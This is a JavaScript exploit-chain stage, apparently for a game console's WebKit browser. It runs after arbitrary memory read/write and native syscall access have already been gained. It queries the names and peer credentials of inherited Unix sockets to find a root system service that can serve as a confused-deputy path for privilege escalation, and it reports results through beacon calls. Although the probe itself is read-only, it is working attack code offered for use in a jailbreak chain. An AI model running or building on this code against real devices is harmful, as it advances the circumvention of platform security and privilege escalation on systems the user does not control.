// cap-62 BORROW probe, stage 4 — identify WebKit's inherited AF_UNIX IPC sockets
//
// Stages 1-3 closed the inherited-privileged-fd lead: every inherited char dev is mundane
// (/dev/deci_std{in,out,err}, /dev/random). The only remaining borrow surface is the two
// inherited AF_UNIX sockets fd3 (so_cred uid0) and fd6 (uid1), plus the fd4 pipe. If one
// connects to a cap-62 system service (SceShellCore/SceSysCore), it is the confused-deputy
// channel (Lead 1). This probe names the peers: getsockname (our bound path), getpeername
// (the service's listening path), and getsockopt LOCAL_PEERCRED (peer uid/gid — is it root?).
//
// NON-DESTRUCTIVE: three read-only socket queries on fixed fds. No send, no connect. Cannot panic.
// Swap over payload.js. Fallback: fd_devls.js.

const SYS_GETPEERNAME = 0x1f; // 31
const SYS_GETSOCKNAME = 0x20; // 32
const SYS_GETSOCKOPT = 0x76;  // 118
const LOCAL_PEERCRED = 0x1;   // getsockopt level 0 on PF_LOCAL

const FDS = [3, 4, 6];        // inherited sockets/pipe (known fixed fds from stage 1)
const ADDR_CAP = 128;         // sockaddr_un buffer
const XUCRED_CAP = 0x60;      // struct xucred (cr_version@0, cr_uid@4, cr_ngroups@8, cr_groups@12..)

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let s4 = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const calls = [];
  const per = {};

  for (const fd of FDS) {
    // getsockname(fd, sn, snlen=ADDR_CAP)
    const sn = malloc(ADDR_CAP), snlen = malloc(4);
    for (let k = 0; k < ADDR_CAP; k += 8) write64(sn + k, 0);
    write32(snlen, ADDR_CAP);
    // getpeername(fd, pn, pnlen=ADDR_CAP)
    const pn = malloc(ADDR_CAP), pnlen = malloc(4);
    for (let k = 0; k < ADDR_CAP; k += 8) write64(pn + k, 0);
    write32(pnlen, ADDR_CAP);
    // getsockopt(fd, 0, LOCAL_PEERCRED, xu, xulen=XUCRED_CAP)
    const xu = malloc(XUCRED_CAP), xulen = malloc(4);
    for (let k = 0; k < XUCRED_CAP; k += 8) write64(xu + k, 0);
    write32(xulen, XUCRED_CAP);

    per[fd] = {
      sn_off: sn - backing, snlen_off: snlen - backing,
      pn_off: pn - backing, pnlen_off: pnlen - backing,
      xu_off: xu - backing, xulen_off: xulen - backing,
    };
    calls.push(poc_syscall(SYS_GETSOCKNAME, [fd, sn, snlen]));
    calls.push(poc_syscall(SYS_GETPEERNAME, [fd, pn, pnlen]));
    calls.push(poc_syscall(SYS_GETSOCKOPT, [fd, 0, LOCAL_PEERCRED, xu, xulen]));
  }

  // slot 0 getpid; then 3 calls per fd in FDS order.
  s4 = { first_slot: 1, per };
  return calls;
}

function readName(off, lenOff) {
  const u8 = (o) => stage_view.getUint8(o);
  const len = stage_view.getInt32(lenOff, true);
  if (len < 2) return `(len=${len})`;
  const fam = u8(off + 1);
  let path = '';
  for (let k = 2; k < Math.min(len, ADDR_CAP) && u8(off + k) !== 0; k++) {
    const c = u8(off + k);
    path += c >= 0x20 && c < 0x7f ? String.fromCharCode(c) : `\\x${c.toString(16)}`;
  }
  return `fam=${fam} len=${len} path="${path}"`;
}

function poc_main() {
  if (!s4) { beacon('SOCKP', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const u32 = (o) => stage_view.getUint32(o, true) >>> 0;

  let idx = s4.first_slot;
  for (const fd of FDS) {
    const p = s4.per[fd];
    const r_sn = slot(idx++), r_pn = slot(idx++), r_xu = slot(idx++);

    beacon('SOCK_NAME', `fd=${fd} getsockname=${r_sn} ${r_sn === 0 ? readName(p.sn_off, p.snlen_off) : ''}`);
    beacon('SOCK_PEER', `fd=${fd} getpeername=${r_pn} ${r_pn === 0 ? readName(p.pn_off, p.pnlen_off) : ''}`);
    if (r_xu === 0) {
      const ver = u32(p.xu_off + 0), uid = u32(p.xu_off + 4), ng = u32(p.xu_off + 8);
      const g0 = u32(p.xu_off + 12);
      beacon('SOCK_CRED', `fd=${fd} LOCAL_PEERCRED ver=${ver} peer_uid=${uid} ngroups=${ng} g0=${g0}`);
    } else {
      beacon('SOCK_CRED', `fd=${fd} LOCAL_PEERCRED=${r_xu} (not a connected PF_LOCAL stream, or no peer)`);
    }
    flush_beacons();
  }
  beacon('SOCKP', 'done — peer path names the service; peer_uid=0 => root service = confused-deputy candidate');
  flush_beacons();
}
